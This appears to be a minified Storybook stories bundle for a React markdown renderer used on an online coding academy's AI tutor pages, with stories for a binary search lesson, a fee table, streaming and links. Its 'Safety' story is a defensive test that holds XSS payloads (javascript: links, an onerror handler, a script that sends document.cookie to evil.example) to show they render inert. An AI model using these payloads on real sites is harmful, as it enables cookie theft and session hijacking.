import{r as e}from"./iframe-DXbzFobU.js";import{M as y}from"./Markdown-DRrH5zOM.js";import{H as pe}from"./Heading-x1iac-Ro.js";import{B as ue}from"./Button-lBOCrm8L.js";import{T as ge}from"./Text-BF6xVqE8.js";import{d as fe}from"./Code-Cdy01-zo.js";import"./preload-helper-Dp1pzeXC.js";import"./cn-HysEarNk.js";import"./CopyButton-C04sUVIk.js";import"./IconButton-BV-lyKSZ.js";import"./Divider-Be0gdJGf.js";import"./Table-BrJh8rz6.js";import"./use-id-BpLVeQzg.js";import"./Link-C5hg4LH2.js";import"./index-DNOizJem.js";import"./Spinner-CMYmeqP6.js";const f=`## Binary search, step by step

Binary search finds a target in a **sorted** array by halving the search range on every step. Instead of checking each element (*linear* search), you compare against the middle and throw away the half that cannot contain the target.

### The idea

1. Keep two pointers, \`lo\` and \`hi\`, around the part of the array that may still hold the target.
2. Look at the middle element, \`arr[mid]\`.
3. If it is smaller than the target, the target is to the right: move \`lo\` past \`mid\`. Otherwise move \`hi\` to \`mid\`.
4. Stop when the range is empty.

### Code

\`\`\`python
def lower_bound(arr: list[int], target: int) -> int:
    """First index whose value is >= target."""
    lo, hi = 0, len(arr)
    while lo < hi:
        mid = lo + (hi - lo) // 2   # avoids overflow in Java / C++
        if arr[mid] < target:
            lo = mid + 1
        else:
            hi = mid
    return lo
\`\`\`

> **Why \`lo + (hi - lo) // 2\`?** In Python integers never overflow, but in Java or C++ \`(lo + hi) / 2\` can exceed \`Integer.MAX_VALUE\` for large arrays. Build the habit now; interviewers notice.

### Complexity

| Case | Comparisons | Time |
|:--|:-:|--:|
| Best | 1 | O(1) |
| Average | ~log₂ n | O(log n) |
| Worst | ⌈log₂ (n + 1)⌉ | O(log n) |

For **n = 1,000,000** that is at most 20 comparisons, against up to a million for a linear scan.

### Practise next

- [x] Revise the loop invariant (\`arr[lo-1] < target <= arr[hi]\`)
- [x] Solve *Search Insert Position*
- [ ] Solve *Find First and Last Position of Element*
- [ ] Try *Search in Rotated Sorted Array* (Module 6, Problem 4)

---

Stuck? Rewatch the [Module 6 lecture](/academy/modules/6/lectures/2) or read the [Python \`bisect\` docs](https://docs.python.org/3/library/bisect.html).`,we=`### Fee breakdown: Scaler Academy, Cohort 7

| Component | Due | Amount |
|:--|:--|--:|
| Registration fee | At admission | ₹10,000 |
| Instalment 1 | 5 Nov 2026 | ₹1,20,000 |
| Instalment 2 | 5 Feb 2027 | ₹1,20,000 |
| Instalment 3 | 5 May 2027 | ₹1,00,000 |
| **Total** | | **₹3,50,000** |

GST (18%) is included. With the **No-cost EMI** option the same total is split over 12 months at **₹29,167/month**; see [EMI partners](/academy/fees#emi).

> Fine print: the registration fee is refundable only within 7 days of admission.`,ye=`### Unsafe input, rendered inert

A link with a script URL: [claim your scholarship](javascript:alert('pwned')) (rendered as text).

An entity-obfuscated one: [also a script](&#106;avascript:alert(1)).

A data URL: [open me](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==).

An image with a script source: ![Tracking pixel](javascript:alert(1))

Inline HTML: <img src=x onerror="alert('xss')"> and <b onclick="steal()">bold?</b>

<script>fetch('https://evil.example/?c=' + document.cookie)<\/script>

<iframe src="https://evil.example"></iframe>

Safe for comparison: [Scaler](https://www.scaler.com), [help](mailto:help@scaler.com).`,ke=`**Short answer:** use a hash map.

Store each number's index as you scan; for every \`x\`, check whether \`target - x\` is already in the map.

\`\`\`js
function twoSum(nums, target) {
  const seen = new Map();
  for (let i = 0; i < nums.length; i++) {
    const need = target - nums[i];
    if (seen.has(need)) return [seen.get(need), i];
    seen.set(nums[i], i);
  }
}
\`\`\`

| Approach | Time | Space |
|:--|--:|--:|
| Brute force | O(n²) | O(1) |
| Hash map | O(n) | O(n) |

- One pass, no sorting
- Works with negatives`,De={title:"AI/Markdown",component:y,tags:["autodocs"],parameters:{docs:{description:{component:["Renders a markdown string (an AI answer, a mentor note, a forum post) with the system’s own atoms:","`Heading`, `Text`, `Link`, `Code` / `CodeBlock` + `CopyButton`, `Table`, `Divider`. Parsing is `marked`’s","lexer only; tokens become React elements, never an HTML string. Raw HTML renders as text, and only","http, https, mailto, tel and relative URLs become links (http(s) and relative for images).","","A server component: an RSC page renders stored markdown with no client JS of its own. `streaming`","repairs a half-arrived tail (open fence, half `**`, half link, half table row) and keeps every","finished block’s DOM. No max width is set; a chat message caps at `max-w-(--size-measure-max)` (72ch)."].join(`
`)}}},args:{children:f,headingLevelStart:2,density:"default",externalLinks:"same-tab",streaming:!1},argTypes:{children:{control:"text"},density:{control:"inline-radio",options:["default","compact"]},externalLinks:{control:"inline-radio",options:["same-tab","new-tab"]},headingLevelStart:{control:{type:"number",min:1,max:6}}},decorators:[t=>e.createElement("div",{className:"max-w-(--size-measure-max)"},e.createElement(t,null))]},i={},c={args:{children:we}},l={args:{children:`### Week 6 checklist

- [x] Watch *Recursion II* (lecture 12)
- [x] Submit **Assignment 4**
- [ ] Book a mock interview with your mentor
- [ ] Revise \`merge sort\` before Friday's contest

### How the contest is scored

3. Each accepted solution earns its problem's points.
4. Wrong submissions cost a penalty:
   - 5 minutes per wrong attempt
   - no penalty for compile errors
     - but they still count towards the attempt limit
5. Ties break on total time.

> Your mentor sees this checklist too. Ticking an item here is not how you mark it done; use the **Progress** tab.`}},d={parameters:{controls:{disable:!0}},render:function(o){const n=f,[r,w]=e.useState(0),[a,he]=e.useState(0);e.useEffect(()=>{w(0);let s=0;const b=setInterval(()=>{s=Math.min(n.length,s+2+Math.floor(Math.random()*8)),w(s),s>=n.length&&clearInterval(b)},30);return()=>clearInterval(b)},[n,a]);const k=r>=n.length;return e.createElement("div",{className:"grid gap-4"},e.createElement("div",{className:"flex flex-wrap items-center gap-3"},e.createElement(ue,{variant:"secondary",size:"sm",onClick:()=>he(s=>s+1)},"Restart stream"),e.createElement(ge,{as:"span",size:"sm",tone:"secondary",className:"tabular-nums","aria-live":"off"},k?"Done":`Streaming… ${r} / ${n.length}`)),e.createElement(y,{...o,streaming:!k},n.slice(0,r)))}},m={args:{children:ye}},h={args:{children:ke,density:"compact"},render:t=>e.createElement("div",{className:"w-[22.5rem] max-w-full rounded-lg border border-border-decorative bg-surface-raised p-4"},e.createElement(y,{...t}))},p={args:{headingLevelStart:3,children:`# Your question

How do I pick between BFS and DFS?

## Short answer

BFS for shortest paths in unweighted graphs; DFS for exhaustive search and cycle detection.

### Rule of thumb

If the answer is "the nearest", think **BFS**.`},render:t=>e.createElement("section",{className:"grid gap-4"},e.createElement(pe,{as:"h2"},"Doubt #4182 · Graphs"),e.createElement(y,{...t}))},be=/^(def|return|while|if|else|for|in|import|from|class|lambda|and|or|not|None|True|False)$/;function ve(t,o){return o!=="python"?null:t.split(/(#[^\n]*|"""[\s\S]*?"""|"[^"\n]*"|'[^'\n]*'|\b\d+\b|\b[A-Za-z_]\w*\b)/).map((r,w)=>{let a=null;return r.startsWith("#")?a="comment":/^["']/.test(r)?a="string":/^\d+$/.test(r)?a="number":be.test(r)?a="keyword":/^[A-Za-z_]\w*$/.test(r)&&t.slice(t.indexOf(r)+r.length).startsWith("(")&&(a="function"),a?e.createElement(fe,{key:w,kind:a},r):r})}const u={args:{children:f.slice(f.indexOf("### Code"),f.indexOf("> **Why")),highlight:ve}},g={args:{externalLinks:"new-tab",children:"Continue with [Module 6, lecture 2](/academy/modules/6/lectures/2), or read the [Python `bisect` docs](https://docs.python.org/3/library/bisect.html). Questions: [help@scaler.com](mailto:help@scaler.com).",renderLink:({href:t,external:o,children:n})=>o||!t.startsWith("/")?null:e.createElement("a",{href:t,"data-router":"next-link"},n)}},Pe=["TutorAnswer","FeeBreakdown","ListsAndTasks","Streaming","Safety","Compact","HeadingLevelStart","WithHighlight","RoutedLinks"];var v,x,S,T,L;i.parameters={...i.parameters,docs:{...(v=i.parameters)==null?void 0:v.docs,source:{originalSource:"{}",...(S=(x=i.parameters)==null?void 0:x.docs)==null?void 0:S.source},description:{story:"The AI tutor explaining binary search: headings, an ordered list, code, a quote, a table, tasks.",...(L=(T=i.parameters)==null?void 0:T.docs)==null?void 0:L.description}}};var A,C,R,M,I;c.parameters={...c.parameters,docs:{...(A=c.parameters)==null?void 0:A.docs,source:{originalSource:`{
  args: {
    children: feeBreakdown
  }
}`,...(R=(C=c.parameters)==null?void 0:C.docs)==null?void 0:R.source},description:{story:"A fee table: right-aligned amounts are Table's numeric cells, in tabular figures.",...(I=(M=c.parameters)==null?void 0:M.docs)==null?void 0:I.description}}};var B,E,H,F,W;l.parameters={...l.parameters,docs:{...(B=l.parameters)==null?void 0:B.docs,source:{originalSource:`{
  args: {
    children: \`### Week 6 checklist

- [x] Watch *Recursion II* (lecture 12)
- [x] Submit **Assignment 4**
- [ ] Book a mock interview with your mentor
- [ ] Revise \\\`merge sort\\\` before Friday's contest

### How the contest is scored

3. Each accepted solution earns its problem's points.
4. Wrong submissions cost a penalty:
   - 5 minutes per wrong attempt
   - no penalty for compile errors
     - but they still count towards the attempt limit
5. Ties break on total time.

> Your mentor sees this checklist too. Ticking an item here is not how you mark it done; use the **Progress** tab.\`
  }
}`,...(H=(E=l.parameters)==null?void 0:E.docs)==null?void 0:H.source},description:{story:"Read-only task lists and nested lists. The glyph is not a control; the state is spoken.",...(W=(F=l.parameters)==null?void 0:F.docs)==null?void 0:W.description}}};var O,N,D,P,z;d.parameters={...d.parameters,docs:{...(O=d.parameters)==null?void 0:O.docs,source:{originalSource:`{
  parameters: {
    controls: {
      disable: true
    }
  },
  render: function Render(args) {
    const full = binarySearchAnswer;
    const [cut, setCut] = React.useState(0);
    const [run, setRun] = React.useState(0);
    React.useEffect(() => {
      setCut(0);
      let at = 0;
      const id = setInterval(() => {
        // Chunks of 2–9 characters, like a token stream.
        at = Math.min(full.length, at + 2 + Math.floor(Math.random() * 8));
        setCut(at);
        if (at >= full.length) clearInterval(id);
      }, 30);
      return () => clearInterval(id);
    }, [full, run]);
    const done = cut >= full.length;
    return <div className="grid gap-4">
        <div className="flex flex-wrap items-center gap-3">
          <Button variant="secondary" size="sm" onClick={() => setRun(r => r + 1)}>
            Restart stream
          </Button>
          <Text as="span" size="sm" tone="secondary" className="tabular-nums" aria-live="off">
            {done ? 'Done' : \`Streaming… \${cut} / \${full.length}\`}
          </Text>
        </div>
        <Markdown {...args} streaming={!done}>
          {full.slice(0, cut)}
        </Markdown>
      </div>;
  }
}`,...(D=(N=d.parameters)==null?void 0:N.docs)==null?void 0:D.source},description:{story:"The text arrives in chunks on a timer, as an LLM streams it. The open\nfence renders as a growing CodeBlock, half-typed `**` / links / table rows\nnever flash, and finished blocks keep their DOM.",...(z=(P=d.parameters)==null?void 0:P.docs)==null?void 0:z.description}}};var _,$,U,Y,j;m.parameters={...m.parameters,docs:{...(_=m.parameters)==null?void 0:_.docs,source:{originalSource:`{
  args: {
    children: safetyDoc
  }
}`,...(U=($=m.parameters)==null?void 0:$.docs)==null?void 0:U.source},description:{story:`Hostile input, shown inert: script URLs render as text, raw HTML shows as
the literal text it is, an unsafe image falls back to its alt text.`,...(j=(Y=m.parameters)==null?void 0:Y.docs)==null?void 0:j.description}}};var G,q,J,K,Q;h.parameters={...h.parameters,docs:{...(G=h.parameters)==null?void 0:G.docs,source:{originalSource:`{
  args: {
    children: compactAnswer,
    density: 'compact'
  },
  render: args => <div className="w-[22.5rem] max-w-full rounded-lg border border-border-decorative bg-surface-raised p-4">
      <Markdown {...args} />
    </div>
}`,...(J=(q=h.parameters)==null?void 0:q.docs)==null?void 0:J.source},description:{story:'`density="compact"` in a 360px chat panel: tighter blocks, headings a role smaller, a compact table.',...(Q=(K=h.parameters)==null?void 0:K.docs)==null?void 0:Q.description}}};var V,X,Z,ee,te;p.parameters={...p.parameters,docs:{...(V=p.parameters)==null?void 0:V.docs,source:{originalSource:`{
  args: {
    headingLevelStart: 3,
    children: \`# Your question

How do I pick between BFS and DFS?

## Short answer

BFS for shortest paths in unweighted graphs; DFS for exhaustive search and cycle detection.

### Rule of thumb

If the answer is "the nearest", think **BFS**.\`
  },
  render: args => <section className="grid gap-4">
      <Heading as="h2">Doubt #4182 · Graphs</Heading>
      <Markdown {...args} />
    </section>
}`,...(Z=(X=p.parameters)==null?void 0:X.docs)==null?void 0:Z.source},description:{story:"The markdown sits inside an h2 section, so `#` should be an h3:\n`headingLevelStart={3}`. Levels past h6 clamp.",...(te=(ee=p.parameters)==null?void 0:ee.docs)==null?void 0:te.description}}};var re,ne,ae,se,oe;u.parameters={...u.parameters,docs:{...(re=u.parameters)==null?void 0:re.docs,source:{originalSource:`{
  args: {
    children: binarySearchAnswer.slice(binarySearchAnswer.indexOf('### Code'), binarySearchAnswer.indexOf('> **Why')),
    highlight: toyHighlight as MarkdownProps['highlight']
  }
}`,...(ae=(ne=u.parameters)==null?void 0:ne.docs)==null?void 0:ae.source},description:{story:"Highlighting is opt-in through `highlight(code, lang)`: return `CodeToken`s\n(or a highlighter's output mapped onto them), or `null` for plain text.\nThis story uses a toy regex highlighter; in production run shiki in a\nServer Component and map its tokens onto `CodeToken`.",...(oe=(se=u.parameters)==null?void 0:se.docs)==null?void 0:oe.description}}};var ie,ce,le,de,me;g.parameters={...g.parameters,docs:{...(ie=g.parameters)==null?void 0:ie.docs,source:{originalSource:`{
  args: {
    externalLinks: 'new-tab',
    children: 'Continue with [Module 6, lecture 2](/academy/modules/6/lectures/2), or read the [Python \`bisect\` docs](https://docs.python.org/3/library/bisect.html). Questions: [help@scaler.com](mailto:help@scaler.com).',
    renderLink: (({
      href,
      external,
      children
    }) => external || !href.startsWith('/') ? null : <a href={href} data-router="next-link">
          {children}
        </a>) as MarkdownProps['renderLink']
  }
}`,...(le=(ce=g.parameters)==null?void 0:ce.docs)==null?void 0:le.source},description:{story:'`renderLink` routes links through your router while keeping Link\'s look\n(the element is wrapped in `<Link asChild>`); here a stand-in for\n`next/link` marks internal links. `externalLinks="new-tab"` gives external\nones a new tab and the external glyph.',...(me=(de=g.parameters)==null?void 0:de.docs)==null?void 0:me.description}}};export{h as Compact,c as FeeBreakdown,p as HeadingLevelStart,l as ListsAndTasks,g as RoutedLinks,m as Safety,d as Streaming,i as TutorAnswer,u as WithHighlight,Pe as __namedExportsOrder,De as default};
